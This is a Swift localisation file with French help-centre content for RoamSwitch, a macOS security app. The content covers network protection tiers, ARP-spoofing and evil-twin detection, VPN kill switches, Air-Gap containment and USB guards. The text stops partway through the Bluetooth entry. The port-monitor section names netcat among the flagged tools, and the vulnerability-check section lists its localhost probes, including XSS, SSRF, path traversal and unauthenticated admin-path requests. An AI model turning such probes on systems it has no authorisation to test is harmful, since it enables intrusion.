// ─────────────────────────────────────────────────────────────────────────────
// Mirrored from the RoamSwitch app source tree — RoamSwitch 2.4.24 (build 264).
// The RoamSwitch app is the source of truth. Do NOT edit this copy: changes here
// are not compiled into the shipping app and are overwritten on the next sync.
// Regenerate with ./scripts/sync-from-roamswitch.sh — see SYNC.md.
// ─────────────────────────────────────────────────────────────────────────────
import Foundation

// French (fr) content for `RoamSwitchKnowledgeBase`.
// Translated from the English source (`RoamSwitchKnowledgeBaseContent_en.swift`).
// Every entry id here must also exist in every other
// `RoamSwitchKnowledgeBaseContent_<lang>.swift` file.
extension RoamSwitchKnowledgeBase {
    static func labelsFr() -> MarkdownLabels {
        return MarkdownLabels(
            featuresTitle: "Spécification complète des fonctionnalités et architecture de RoamSwitch",
            featuresIntro: "Le fonctionnement de chaque fonction de sécurité de RoamSwitch, avec ses réglages par défaut et ses limites.",
            alertsTitle: "Catalogue des alertes et notifications de RoamSwitch",
            alertsIntro: "Chaque bannière de notification, avertissement et fenêtre d'urgence affichés par RoamSwitch, avec leur cause, la défense automatique déclenchée et les actions recommandées étape par étape.",
            settingsTitle: "Guide des réglages et de l'utilisation de RoamSwitch",
            settingsIntro: "Instructions pas à pas pour chaque réglage, interrupteur, liste d'autorisation et politique de RoamSwitch.",
            troubleshootingTitle: "Dépannage et questions fréquentes de RoamSwitch",
            troubleshootingIntro: "Réponses officielles aux questions fréquentes, aux autorisations et approbations, à l'installation de Homebrew / ClamAV / blueutil, aux faux positifs et à la conception de la confidentialité.",
            summary: "Résumé",
            overview: "Aperçu",
            detailsHeading: "Détails et causes",
            adviceHeading: "Que faire",
            recommendation: "Recommandation",
            bestPractice: "Bonne pratique",
            advice: "Conseil"
        )
    }

    static func contentFr() -> [LocalizedEntry] {
        var list: [LocalizedEntry] = []
        list.append(contentsOf: featuresFrNetwork())
        list.append(contentsOf: featuresFrMalware())
        list.append(contentsOf: featuresFrAudit())
        list.append(contentsOf: alertsFrNetwork())
        list.append(contentsOf: alertsFrMalware())
        list.append(contentsOf: settingsFr())
        list.append(contentsOf: troubleshootingFrSetup())
        list.append(contentsOf: troubleshootingFrOperation())
        return list
    }

    // MARK: - Features: network & devices

    private static func featuresFrNetwork() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "feat_network_autoswitch",
                title: "Basculement automatique de la sécurité réseau & filtre de paquets PF (3 niveaux)",
                summary: "Compare l'adresse MAC de la passerelle du réseau actuel à vos réseaux enregistrés et applique automatiquement le niveau de protection correspondant. Les réseaux non enregistrés reçoivent le niveau « Protection par défaut en déplacement » (initialement Verrouillage maximal). Disponible dans l'édition gratuite.",
                details: """
                • 🟢 Approuvé (Ouvert - Débloqué) : par exemple à la maison. Pare-feu désactivé ; services de partage (SSH / SMB / Partage d'écran) et AirDrop autorisés.
                • 🟡 Protection standard (Pare-feu & Furtivité) : par exemple au travail ou en partage de connexion. Le coupe-feu de macOS bloque toutes les connexions entrantes et le mode furtif est activé. Il ne répond pas aux ping (requêtes d’écho ICMP) venant de l’extérieur, sauf via le tunnel Tailscale. Contrairement au verrouillage maximal, le partage de fichiers, le partage d’écran et la session à distance (SSH) restent actifs, mais aucun autre appareil ne peut les utiliser. Réglez un réseau sur 🟢 Approuvé pour y accepter des connexions ou répondre au ping.
                • 🔴 Verrouillage maximal (Partage bloqué & AirDrop désactivés) : cafés, Wi-Fi public, réseaux non enregistrés. Tout le trafic entrant est bloqué, les connexions entrantes au partage de fichiers et au partage d'écran sont refusées (les services restent actifs), AirDrop est désactivé. Il ne répond pas aux ping (requêtes d’écho ICMP) venant de l’extérieur, sauf via le tunnel Tailscale. La session à distance (SSH) reste active ; le pare-feu refuse les connexions venant d'autres machines.
                • Logique de décision : lors d'un changement de réseau, l'adresse MAC de la passerelle est lue et comparée aux réseaux enregistrés. Les événements de chemin qui ne changent pas la passerelle (renouvellement DHCP, itinérance Wi-Fi) ne déclenchent pas de réévaluation complète.
                • Détails internes : l'assistant privilégié `RoamSwitchHelper` (via XPC) gère une ancre `pfctl` dédiée, ce qui permet de rejeter les paquets au niveau du noyau.
                • Dérogation manuelle : depuis Dérogation manuelle, vous pouvez choisir, pour chaque niveau, Jusqu'à la déconnexion (Recommandé), Pendant 1 heure, Pendant 4 heures, ou Jusqu'à annulation manuelle (voir set_manual_override).
                • Abaissement selon l'état de ce Mac (Pro, activé par défaut) : même sur un réseau enregistré en « Approuvé (Ouvert) », le niveau reste en « Protection standard » tant qu'un signe de compromission de ce Mac est enregistré. Un signe est un enregistrement de gravité high ou plus issu du rançongiciel (fichiers leurres, entropie), de la menace d'exécution liée à XProtect, des honeytokens d'identifiants, des identifiants du navigateur, des reverse shells, de l'enregistreur d'exécution de processus ou des entrées de lancement automatique (LaunchAgent/Daemon, fichiers de démarrage du shell, etc.), survenu dans les 6 dernières heures (la fenêtre est réglable de 1 à 72 heures avec `defaults write com.tetsuharu.RoamSwitch RoamSwitch.DevicePosture.WindowHours -int N`). Un enregistrement qu'une personne a clos par « libérer » ou « autoriser » ne compte pas. Les enregistrements ARP, de paramètres réseau, de force brute SSH, d'anomalie de port et ClickFix ne comptent pas non plus, car ils ne signalent pas une compromission de ce Mac. Le niveau ne descend que jusqu'à « Protection standard », jamais jusqu'au verrouillage maximal ; une dérogation manuelle et un Air-Gap ne sont pas modifiés. La vérification se refait chaque minute et à chaque nouvel enregistrement ; une notification est envoyée à l'abaissement et une au rétablissement. « Vérifié (rétablir la confiance) » dans le menu ignore tous les signes antérieurs à cet instant et rétablit le niveau aussitôt. Désactivation : « Maintenir les réseaux de confiance en « Protection standard » en cas de signes de compromission (Pro) » dans le menu.
                • Notification de changement : quand le niveau de protection change (fixé manuellement, verrouillage maximal compris), une notification indique l'ancien et le nouveau niveau et la raison (manuel, réseau enregistré, réseau non enregistré, pas de réseau), et elle reste dans l'historique des notifications. Réappliquer le même niveau, et le premier niveau après le lancement, n'en déclenchent pas. L'abaissement et le retour selon l'état de ce Mac ont leur propre notification, ci-dessus.
                """,
                recommendation: "Enregistrez votre domicile et les autres bureaux sûrs via « Enregistrer le réseau actuel », et laissez le Verrouillage maximal s'appliquer automatiquement partout ailleurs."
            ),
            LocalizedEntry(
                id: "feat_network_history_guard",
                title: "Apprentissage de l'historique réseau & détection de jumeau maléfique (Wi-Fi similaire) (Pro)",
                summary: "Apprend, uniquement sur ce Mac, quelles adresses MAC de passerelle chaque SSID Wi-Fi a utilisées, et avertit d'un possible jumeau maléfique (point d'accès factice) lorsque vous rejoignez un SSID inconnu dont le nom ressemble étrangement à un réseau déjà utilisé.",
                details: """
                • Ce qui est appris : pour chaque SSID, les adresses MAC de passerelle observées (jusqu'à 8 par SSID, pour le Wi-Fi maillé), stockées dans `~/Library/Application Support/RoamSwitch/network_history.json`. Jusqu'à 200 SSID, le plus ancien étant supprimé en premier. Rien n'est envoyé hors de l'appareil.
                • Test de ressemblance : distance d'édition (Levenshtein) insensible à la casse. Les noms de moins de 6 caractères sont exemptés, et la distance autorisée augmente lentement avec la longueur (1 à 2 caractères), de sorte que des SSID génériques par défaut comme « ASUS » ou « TP-Link_5G » qui coïncident par hasard ne déclenchent jamais l'alerte.
                • Contrôle des faux positifs : le même matériel de passerelle diffusant un second SSID (réseau invité, routeur renommé) n'est pas signalé. Un SSID connu observé avec une nouvelle adresse MAC de passerelle (routeur remplacé) est enregistré mais n'alerte jamais à lui seul.
                • Pendant qu'une usurpation ARP est détectée, l'observation est ignorée afin que l'adresse MAC d'un attaquant ne soit jamais apprise comme légitime.
                • L'avertissement est une alerte en temps réel, envoyée en Pro. L'historique appris est accessible via l'outil MCP `get_network_history`.
                • macOS ne donne le nom du réseau Wi-Fi (SSID) qu’aux apps ayant l’autorisation des Service de localisation. Sans le nom, la détection des faux points d’accès au nom proche ne fonctionne pas. Le menu affiche « connecté (nom indisponible) » et le type de chiffrement est vérifié sans le nom. L’élément de menu explique pourquoi et permet, si vous le souhaitez, de demander l’autorisation des Service de localisation (RoamSwitch ne lit pas la position du Mac).
                """,
                recommendation: "Si vous recevez cet avertissement, ne saisissez pas d'identifiants sur ce Wi-Fi et vérifiez le vrai nom et l'emplacement du réseau. Un tunnel VPN (feat_vpn_tunnel) est la contre-mesure la plus fiable."
            ),
            LocalizedEntry(
                id: "feat_arp_spoof_guard",
                title: "Détection d'usurpation ARP (usurpation réseau) & blocage automatique (Pro)",
                summary: "Détecte l'usurpation ARP, où un attaquant sur le même réseau se fait passer pour le routeur afin d'espionner ou de modifier le trafic (attaque de l'intercepteur). Sur les réseaux en Verrouillage maximal, le réseau est coupé immédiatement ; sur les autres niveaux, une notification vous informe et vous laisse décider.",
                details: """
                • Détection : l'adresse IP de la passerelle par défaut reste identique tandis que son adresse MAC change soudainement. Outre les événements de changement de réseau, une interrogation dédiée toutes les 15 secondes détecte aussi les attaques qui commencent en cours de session.
                • Réponse : sur un réseau en Verrouillage maximal, confinement Air-Gap immédiat (feat_airgap_containment). Sur les réseaux Approuvé ou Protection standard, notification uniquement, et vous pouvez déclencher le confinement depuis « Surveillance des ports et appareils » avec « Usurpation ARP détectée — couper tout le réseau maintenant ». Cela évite les déclenchements erronés dus aux redémarrages de routeur ou à l'itinérance maillée, et empêche qu'un unique paquet ARP falsifié soit utilisé comme arme pour provoquer une panne auto-infligée.
                • Par défaut : l'option de menu « Blocage automatique à la détection d'usurpation ARP (usurpation réseau) (Pro) » est activée automatiquement lors de la première activation d'une licence Pro (set_pro_default_guards).
                • Rôle : il s'agit d'une réponse a posteriori. La prévention est assurée par l'épinglage ARP/NDP de la passerelle (feat_gateway_arp_lock) et le tunnel VPN (feat_vpn_tunnel).
                • Les incidents sont enregistrés dans la chronologie des incidents (feat_containment_incident_timeline) sous la référence MITRE ATT&CK T1557.
                """,
                recommendation: "Gardez cette fonction activée. Pour une protection MITM renforcée, ajoutez le tunnel VPN ; pour une prévention sans infrastructure supplémentaire, ajoutez l'épinglage ARP/NDP de la passerelle."
            ),
            LocalizedEntry(
                id: "feat_gateway_arp_lock",
                title: "Épinglage ARP/NDP de la passerelle (Préventif) (Pro)",
                summary: "Lorsque vous rejoignez un réseau non fiable, épingle les adresses MAC de la passerelle, du routeur IPv6 et de tout serveur DNS local en tant qu'entrées statiques du cache de voisinage, empêchant les attaques de l'intercepteur par usurpation ARP/NDP avant qu'elles ne commencent. Désactivé par défaut.",
                details: """
                • Activation : « Surveillance des ports et appareils » → « Épingler l'ARP/NDP de la passerelle sur les réseaux non fiables (préventif) (Pro) ».
                • Fonctionnement : à la connexion, les adresses MAC actuelles sont lues et l'assistant les épingle en tant qu'entrées permanentes avec `arp -s` / `ndp -s`. Le noyau ignore ensuite les réponses ARP falsifiées et les annonces de voisinage pour ces IP.
                • Portée : uniquement ces trois types d'entrées. Rien n'est épinglé sur les réseaux Approuvés (ouverts), de sorte qu'un redémarrage du routeur domestique ne coupe jamais la connexion. Les épinglages sont effacés et recréés à chaque changement de réseau.
                • Limite (confiance à la première utilisation) : la première adresse MAC observée est approuvée, donc un attaquant déjà présent avant votre connexion pourrait faire épingler sa propre adresse MAC. Si vous ne pouvez pas accepter cette hypothèse, utilisez le tunnel VPN.
                • Reflété dans le point « Épinglage ARP de la passerelle (défense préventive contre les attaques MITM) » de l'audit de sécurité Mac.
                """,
                recommendation: "Une bonne défense MITM légère lorsqu'un VPN n'est pas pratique. Peut être combinée avec le tunnel VPN (le VPN étant la défense principale, ceci un complément)."
            ),
            LocalizedEntry(
                id: "feat_vpn_tunnel",
                title: "Tunnel VPN (WireGuard / Tailscale, avec coupe-circuit) (Pro)",
                summary: "Établit automatiquement un tunnel chiffré sur les réseaux non fiables afin que les attaques de l'intercepteur ne voient que du texte chiffré. Choisissez WireGuard (fichier de configuration) ou Tailscale (nœud de sortie) comme backend. Ne dépend pas de l'intégrité de la couche 2 (ARP/NDP), ce qui en fait la défense anti-MITM principale. Aucune autorisation Network Extension requise.",
                details: """
                • Backend : « Surveillance des ports et appareils » → « Tunnel VPN (anti-MITM sur réseaux non fiables) (Pro) » → « Backend », puis choisissez WireGuard ou Tailscale. Seul le backend sélectionné fonctionne.
                • WireGuard : nécessite `wireguard-tools` de Homebrew (`brew install wireguard-tools`). Importez une configuration avec « Importer une config WireGuard (.conf)… ». Vous fournissez vous-même la configuration (Mullvad, IVPN, Proton VPN, votre propre serveur, votre employeur) ; RoamSwitch ne fournit pas de serveurs VPN.
                • Coupe-circuit WireGuard : pf applique « block drop all » avec des exceptions uniquement pour lo, l'interface du tunnel, la poignée de main UDP vers le point de terminaison, le DHCP et l'ICMP. Rien ne fuit en clair pendant que le tunnel est coupé.
                • `DNS` dans le fichier de configuration : s'il est défini, ce DNS est utilisé pendant la connexion au VPN, et non le DNS sécurisé de la protection DNS contre les menaces. À la déconnexion, le DNS revient automatiquement à ce que prévoient vos réglages de la protection DNS contre les menaces. Avec une configuration sans `DNS`, le DNS sécurisé reste utilisé.
                • Tailscale : pour les personnes qui utilisent déjà Tailscale. RoamSwitch ne l'installe pas et ne se connecte pas ; il lit `tailscale status` et exécute `tailscale set --exit-node=<nœud>`. Un nœud de sortie est requis (tout le trafic y passe). Un nœud de sortie hors ligne est indiqué dans la ligne d'état. S'il s'arrête en cours d'utilisation, vous êtes prévenu une fois et le VPN n'est pas coupé. S'il a été retiré parce qu'il était hors ligne, RoamSwitch se reconnecte automatiquement à son retour en ligne.
                • Seule la CLI Tailscale de Homebrew est utilisable : `brew install tailscale` → `sudo tailscaled install-system-daemon` → `sudo tailscale up`. Les apps Tailscale (la version App Store et l'app du site de Tailscale) ne peuvent pas être pilotées avec `tailscale set` depuis l'extérieur de l'app ; choisissez alors le nœud de sortie dans l'app Tailscale, RoamSwitch se chargeant uniquement de l'affichage de l'état et du coupe-circuit.
                • Coupe-circuit Tailscale (désactivé par défaut, optionnel) : pf laisse passer uniquement lo, l'interface utun de Tailscale, le CGNAT 100.64.0.0/10, le DNS, STUN 3478, 41641, TCP 443 vers toute destination (également utilisé par DERP), le DHCP et l'ICMP. Plus permissif que WireGuard (« difficile à faire fuir » plutôt qu'étanche), et peut sur certains réseaux gêner la connectivité propre de Tailscale, d'où son caractère optionnel. HTTPS et DNS ne sont pas bloqués et peuvent passer hors du VPN. Si vous utilisez votre propre serveur Headscale, faites-le écouter sur le port 443. Avec un autre port, Tailscale ne peut plus se connecter s’il est redémarré pendant que le kill switch est actif. Dans ce cas, choisissez « Déconnecter », puis reconnectez-vous.
                • Automatique : le tunnel/nœud de sortie s'active sur les réseaux non fiables, se désactive sur les réseaux fiables. Après « Déconnecter », WireGuard reste arrêté jusqu'à ce que vous changiez de réseau ou choisissiez « Se connecter ». Si la licence n'est plus valide, le tunnel et le coupe-circuit sont désactivés, avec une notification, lorsque vous changez de réseau ou choisissez « Déconnecter ». Désactiver la licence coupe aussitôt le VPN connecté par RoamSwitch et son coupe-circuit.
                """,
                recommendation: "La protection la plus efficace si vous utilisez souvent le Wi-Fi public. Utilisateurs de Tailscale : installez la CLI et choisissez le backend Tailscale plus un nœud de sortie. Sinon, `brew install wireguard-tools` avec le fichier `.conf` de votre fournisseur VPN est la voie la plus simple."
            ),
            LocalizedEntry(
                id: "feat_airgap_containment",
                title: "Confinement d'urgence Air-Gap (coupure réseau totale, désactivation du Wi-Fi, filet de sécurité de rétablissement automatique)",
                summary: "Le confinement d'urgence partagé utilisé lorsqu'une menace grave est détectée (rançongiciel, détection de malware par XProtect, usurpation ARP, ClickFix). Il bloque tout le trafic entrant et sortant. Il coupe aussi les connexions déjà ouvertes. Pour les déclencheurs de faible confiance (comme ClickFix), le réseau revient automatiquement en 10 minutes maximum, même après un plantage ou un redémarrage. Les déclencheurs de forte confiance (leurre de rançongiciel, détection XProtect, usurpation ARP sur un réseau en Verrouillage maximal, confinement ARP lancé avec « Couper tout le réseau maintenant » depuis l'avertissement d'usurpation) ne se rouvrent jamais d'eux-mêmes : après 1 heure au plus de coupure totale, ils passent en mode dégradé, qui continue de bloquer les nouvelles connexions sortantes.",
                details: """
                • Fonctionnement : l'assistant privilégié charge pf avec « block drop all » (sauf la boucle locale) et relit la règle pour confirmer. Le trafic sortant est également coupé, ce qui empêche l'exfiltration de clés ou de données vers un serveur C2. Si l'application échoue, jusqu'à 3 nouvelles tentatives sont effectuées (délai de 8 secondes chacune) ; si cela échoue encore, le message « Échec de la coupure réseau automatique » s'affiche et vous demande de vous déconnecter manuellement. Il ne prétend jamais à une isolation qui ne serait pas réelle.
                • Désactivation du Wi-Fi : pf ne fait que rejeter les paquets tandis que l'adaptateur reste associé, donc les confinements par usurpation ARP, rançongiciel et XProtect désactivent aussi le Wi-Fi lui-même via `networksetup` (activé par défaut ; réglage interne `RoamSwitch.AirGapAutoWiFiKillEnabled`). Le confinement ClickFix ne désactive pas le Wi-Fi.
                • Libération : lever le confinement depuis la fenêtre d'urgence ou la notification retire le blocage pf et réactive le Wi-Fi. L'élément de la barre des menus « Lever l'isolement Air-Gap » est toujours disponible, y compris en version gratuite et même si une licence Pro expire en plein incident. Les notifications sur l'état de l'isolation (démarrée, dégradée, levée, échouée) parviennent aussi aux utilisateurs gratuits ; les alertes de détection restent Pro.
                • Filet de sécurité : si personne ne le lève (y compris après un plantage de l'app ou un redémarrage du Mac), une minuterie côté assistant agit selon la confiance du déclencheur. Faible confiance (ClickFix, heuristiques génériques, un Air-Gap manuel simple sans avertissement) : l'Air-Gap est levé de force après 10 minutes et le Wi-Fi est rétabli. Forte confiance (leurre de rançongiciel, détection XProtect, usurpation ARP sur un réseau en Verrouillage maximal, confinement ARP lancé avec « Couper tout le réseau maintenant » depuis l'avertissement d'usurpation) : Air-Gap total pendant 1 heure au plus, puis mode dégradé. En mode dégradé, les nouvelles connexions sortantes (hors DHCP) restent bloquées, mais le Wi-Fi est réactivé pour que vous voyiez sur quel réseau vous êtes ; il ne s'ouvre jamais sur minuterie. Un isolement dû à un leurre de rançongiciel ou à une détection XProtect reste en place jusqu'à ce que vous le leviez. Un isolement dû à une usurpation ARP prend fin lorsque vous le levez ou qu'une nouvelle vérification confirme que la cause a disparu. La nouvelle vérification commence environ 10 minutes après la coupure totale et, si la disparition de la cause est vérifiée, lève l'isolement sans attendre la limite de 1 heure (comme l'édition Linux) ; tant que la radio Wi-Fi est coupée, le cache ARP est illisible, donc la vérification a lieu une fois que le mode dégradé rallume la radio. Pour le confinement ARP, la nouvelle vérification lit le cache ARP (seulement tant que l'entrée de la passerelle manque, elle envoie d'abord une requête ARP sur le lien, que l'isolement ne bloque pas car ce n'est pas du trafic IP) et ne considère la cause comme disparue que si l'adresse MAC de confiance de la passerelle apparaît lors de 3 vérifications consécutives couvrant au moins 60 secondes (une autre MAC, une entrée absente ou incomplète, une MAC en double ou un cache illisible font repartir de zéro). Les connexions déjà ouvertes sont coupées à l'activation de l'Air-Gap puis à nouveau au passage en mode dégradé.
                • Porte de démarrage : juste après le démarrage, avant que l'app n'applique sa politique, une porte pf refusant par défaut est en vigueur ; elle se libère d'elle-même après 90 secondes maximum.
                """,
                recommendation: "Lorsque le confinement se déclenche, lisez d'abord la notification, quittez les applications suspectes et lancez une analyse avant de lever le confinement. Si vous savez qu'il s'agit d'un faux positif, levez-le immédiatement."
            ),
            LocalizedEntry(
                id: "feat_port_anomaly_guard",
                title: "Blocage automatique des ports d'écoute inconnus & isolement des serveurs de développement (Pro)",
                summary: "Surveille chaque port TCP en écoute et, lorsqu'un exécutable qui n'était pas exposé auparavant se met soudainement à écouter sur 0.0.0.0, bloque l'accès à ce port depuis le réseau local. Les serveurs de développement et les serveurs d'IA locaux peuvent aussi être isolés sur 127.0.0.1 en un clic.",
                details: """
                • Surveillance : les ports en écoute sont analysés toutes les 2 secondes (toutes les 5 secondes lorsque libproc ne renvoie rien et que l'analyse passe par lsof). L'identité repose sur le chemin de l'exécutable, de sorte qu'une application connue qui change simplement de numéro de port ne déclenche rien. L'état juste après l'activation est enregistré comme référence.
                • Blocage automatique : lorsqu'un exécutable inconnu commence à exposer un port, pf bloque uniquement l'accès externe (le Mac lui-même et localhost peuvent continuer à l'utiliser). Cela permet de détecter une porte dérobée implantée par une faille zero-day sans connaître la famille du malware.
                • Exclus : les démons système signés par Apple sous `/System/Library` ou `/usr/libexec` (par exemple rapportd, nécessaire pour Handoff, AirPlay, AirDrop). Les outils généraux sous `/usr/bin`, comme `/usr/bin/python3` ou `/usr/bin/nc`, sont quand même signalés.
                • Services à risque : identifie les services souvent exposés sans authentification, comme Redis (6379), MongoDB (27017), Memcached (11211), Elasticsearch (9200), VNC (5900), ainsi que les serveurs d'IA locaux comme Ollama (11434), LM Studio (1234), Gradio (7860) et vLLM (8000).
                • Isolement des serveurs de développement : ouvrez le port depuis « Ports exposés » et choisissez « 🛡️ Audit de sécurité du port… » → « Isoler le port » pour le restreindre à 127.0.0.1 (Pro).
                • Faux positifs : autorisez de façon permanente via le bouton « Autoriser » de la notification ou depuis l'écran d'audit des ports. Désactiver cette protection (ou une licence expirée) libère tous les blocages créés.
                • Levée automatique: Quand un port bloqué automatiquement est vu deux fois de suite à l'écoute uniquement sur 127.0.0.1 (cette machine seulement), le blocage est levé automatiquement et consigné dans l'historique des notifications. S'il est de nouveau exposé au réseau, il est bloqué à nouveau. Un port bloqué à la main n'est jamais levé.
                • Par défaut : activé automatiquement lors de la première activation de Pro. L'historique des incidents est accessible via l'outil MCP `get_port_anomaly_incidents`.
                """,
                recommendation: "Liez vos serveurs de développement et vos LLM locaux à `127.0.0.1` (par exemple `OLLAMA_HOST=127.0.0.1 ollama serve`, `npm run dev -- -H 127.0.0.1`)."
            ),
            LocalizedEntry(
                id: "feat_active_vuln_scan",
                title: "Vérification active des vulnérabilités — désactivée par défaut",
                summary: "Pour les services détectés sur ce Mac lui-même (127.0.0.1), vérifie avec des sondes minimales en lecture seule s'ils répondent réellement sans authentification. Désactivée par défaut ; nécessite une activation explicite et une confirmation à chaque exécution.",
                details: """
                • Activation : « Surveillance des ports et appareils » → « Vérification active des vulnérabilités ». Cela déverrouille uniquement le bouton « Exécuter la vérification active » dans l'écran d'audit des ports ; rien n'est envoyé de son propre chef, et chaque exécution demande d'abord « Envoyer la demande de vérification ? ».
                • Uniquement vers 127.0.0.1 : rien n'est jamais envoyé à un autre hôte.
                • Accès non authentifié : sondes uniques, à délai court et non destructives vers Redis (PING), Memcached (stats) et MongoDB (listDatabases).
                • Serveurs de développement génériques : vérifie une mauvaise configuration CORS (Origin reflété avec identifiants), la traversée de chemin, les redirections ouvertes, le XSS réfléchi (une chaîne inoffensive sans script est envoyée en GET pour voir si elle est écrite dans la page sans échappement) et la SSRF (un serveur qui récupère une URL qu'on lui donne, même vers un port d'écoute à nous sur cette machine).
                • Correspondance avec des CVE connues : pour Redis / Memcached accessibles sans authentification, la version est lue via une requête non destructive et comparée aux plages de versions de CVE connues. Aucune charge utile d'exploitation n'est envoyée.
                • Pour les ports des serveurs de développement (127.0.0.1), elle vérifie aussi qu'aucune page d'administration ni API ne répond sans connexion (sonde webvuln-unauth-admin). Sans cookie ni identifiants, elle envoie un GET à chacun de 7 chemins fixes (/admin, /api/admin, /api/users, /api/v1/users, /api/v1/user, /actuator/env, /swagger-ui/index.html) et ne signale que si la réponse est 200 et contient des données (un tableau JSON non vide, un objet JSON qui n'est pas une erreur, une page HTML avec un tableau d'utilisateurs ou Swagger UI). Une page de connexion, une redirection, une coquille de SPA et {"error":"unauthorized"} ne sont pas signalées. Elle n'essaie jamais de se connecter, ne devine rien et ne fait pas de fuzzing. Les effets de bord déclarés sont des traces dans les journaux de la cible et un certain nombre de requêtes. Elle sert à repérer les applications qui se contentent de masquer un menu dans le navigateur sans vérifier l'autorisation côté serveur.
                • Également disponible via l'outil MCP `run_active_vuln_scan` (ses sondes visent uniquement localhost).
                • Dans le résultat de l'outil MCP, un constat dont le contrôle avait été jugé sans problème lors d'une exécution précédente porte `previouslySafeAt` (l'heure de cette exécution). Cela ne prouve pas qu'un correctif a été annulé, car un autre programme sur le même port apparaît de la même façon.
                """,
                recommendation: "Activez cette fonction uniquement lorsque vous souhaitez vérifier si Redis, Docker, un LLM local ou similaire fonctionnant sur votre propre Mac est réellement accessible sans authentification."
            ),
            LocalizedEntry(
                id: "feat_nmap_nse",
                title: "Analyse complémentaire nmap NSE (couche supplémentaire pour la Vérification active des vulnérabilités)",
                summary: "Lorsque « Vérification active des vulnérabilités » est également activée, exécute les scripts NSE de la catégorie « safe » du nmap installé sur le système contre les ports exposés afin d'ajouter une couverture de protocoles que les propres sondes de ce produit n'ont pas (clés d'hôte SSH, bannières SMTP, etc.). Le résultat est le propre jugement de nmap, non revérifié indépendamment par ce produit.",
                details: """
                • Inclus automatiquement : s'exécute automatiquement dès que « Vérification active des vulnérabilités » est activée ; il n'existe pas de réglage séparé pour cela. nmap n'est jamais installé automatiquement — cela ne prend effet que s'il est déjà installé sur le système (par ex. via Homebrew) ; sinon, rien ne se passe.
                • Sélection des scripts : `safe and not broadcast and not external`. La seule catégorie « safe » ne suffit pas — les scripts `broadcast` interrogent tout le réseau local via multidiffusion/diffusion, pas seulement l'hôte cible, et les scripts `external` (par ex. `vulners.nse`) envoient réellement le service/la version détectés à un tiers tel que vulners.com. Les deux contredisent le principe de conception de ce produit consistant à ne toucher que 127.0.0.1 et jamais aucun autre hôte ni serveur externe, d'où leur exclusion.
                • Délai d'expiration : 15 secondes par script (`--script-timeout 15s`). Certains scripts « safe » peuvent s'exécuter indéfiniment contre des API HTTP non standard, privant les autres ports de résultats sans cette limite.
                • Portée : les mêmes ports déjà confirmés ouverts que ceux utilisés par « Vérification active des vulnérabilités » elle-même.
                """,
                recommendation: "Considérez les constats de nmap comme des informations de référence : examinez leur contenu et n'agissez que s'ils sont réellement pertinents."
            ),
            LocalizedEntry(
                id: "feat_usb_keyboard_guard",
                title: "Protection physique du port contre USB non autorisé / BadUSB (Approbation du clavier & analyse du rythme de frappe) (Pro)",
                summary: "Lorsqu'un clavier USB inconnu ou un câble modifié (Rubber Ducky, O.MG Cable, Flipper Zero et similaires) est branché, les frappes de cet appareil sont bloquées jusqu'à ce que vous l'approuviez, empêchant l'injection automatisée de commandes. Analyse aussi les intervalles de frappe et avertit lorsqu'ils semblent scriptés.",
                details: """
                • Détection : IOHIDManager repère les nouveaux claviers en temps réel. Le clavier intégré est approuvé automatiquement.
                • Blocage : l'appareil non approuvé est saisi de manière exclusive (Seize IOHIDDevice), de sorte que seules les frappes de cet appareil n'atteignent pas le système ; les autres claviers continuent de fonctionner. Ce n'est qu'en cas d'échec de la saisie exclusive qu'un blocage par CGEventTap est utilisé en repli, ce qui requiert l'autorisation Accessibilité.
                • Approbation : une fenêtre au premier plan propose « Faire confiance et autoriser » ou « Rejeter et maintenir le blocage ». Les claviers autorisés sont ajoutés à la liste d'autorisation.
                • Analyse du rythme de frappe : pendant le blocage, les intervalles de frappe de l'appareil continuent d'être mesurés. Après au moins 5 intervalles, une moyenne de 12 ms ou moins, ou de 45 ms ou moins avec une très grande régularité (coefficient de variation de 0,35 ou moins), déclenche un avertissement « présente des signes de frappe scriptée ». Cela capture une vitesse et une régularité mécaniques qu'aucun humain ne produit, à titre de preuve supplémentaire uniquement ; cela ne change pas la décision de blocage.
                • Désactivée par défaut. Activez-la via « Surveillance des ports et appareils » → « Protection physique du port contre USB non autorisé / BadUSB (Pro) » ; gérez la liste d'autorisation dans « Paramètres de protection USB / BadUSB… ». À l'activation, macOS demande l'autorisation « Surveillance de l'entrée ». Sans elle, un clavier nouvellement connecté n'est pas détecté.
                """,
                recommendation: "Si vous utilisez des claviers externes, n'enregistrez que ceux que vous avez branchés vous-même avec « Faire confiance et autoriser ». Rejetez et débranchez toujours un appareil qui déclenche l'avertissement de frappe scriptée."
            ),
            LocalizedEntry(
                id: "feat_usb_storage_guard",
                title: "Blocage automatique du stockage USB non autorisé & analyse automatique ClamAV (Pro)",
                summary: "Un lecteur USB ou un disque externe qui ne figure pas dans la liste d'autorisation n'est pas monté tant que vous n'avez pas répondu s'il faut l'autoriser ou l'éjecter (si l'extension système ne fonctionne pas, il est monté en lecture seule). Les appareils autorisés sont utilisables avec la permission configurée dès leur connexion et sont analysés avec ClamAV en arrière-plan.",
                details: """
                • Surveillance : DiskArbitration détecte instantanément les montages de volumes externes/amovibles.
                • Appareils non enregistrés : une boîte de dialogue propose « Autoriser en lecture-écriture », « Autoriser en lecture seule » ou « Éjecter ». L'appareil n'est pas monté tant que vous n'avez pas répondu (si l'extension système ne fonctionne pas, il est remonté en lecture seule). Éjecter démonte et éjecte immédiatement.
                • Appareils autorisés : la permission de la liste d'autorisation (Lecture seule / Lecture-écriture) est appliquée dès la connexion, et l'analyse ClamAV s'exécute en arrière-plan pendant que l'appareil reste utilisable. Seul un appareil dont l'identité matérielle diffère de celle autorisée reste en lecture seule jusqu'à la fin de l'analyse.
                • Infection : si un malware est détecté, le volume est éjecté automatiquement et une alerte urgente est envoyée.
                • Lecteurs reformatés : si l'UUID du volume change mais que l'identité matérielle, y compris le numéro de série, correspond, l'approbation est conservée (l'ID fabricant/produit seul ne compte jamais comme une correspondance).
                • Portée : couvre l'exfiltration de données et les charges malveillantes via le stockage. Les appareils BadUSB de type HID se faisant passer pour des claviers sont gérés par feat_usb_keyboard_guard.
                """,
                recommendation: "N'ajoutez à la liste d'autorisation que les lecteurs USB que vous utilisez pour le travail, et privilégiez la permission Lecture seule sur les Mac traitant des données sensibles."
            ),
            LocalizedEntry(
                id: "feat_bluetooth_guard",
                title: "Désactivation automatique du Bluetooth sur les réseaux non fiables (Pro)",
                summary: "Lorsque vous rejoignez un réseau en déplacement où le Verrouillage maximal s'applique, le Bluetooth est désactivé automatiquement pour réduire l'exposition aux appairages non sollicités et aux attaques BLE, et rétabli lorsque vous retrouvez un réseau fiable.",
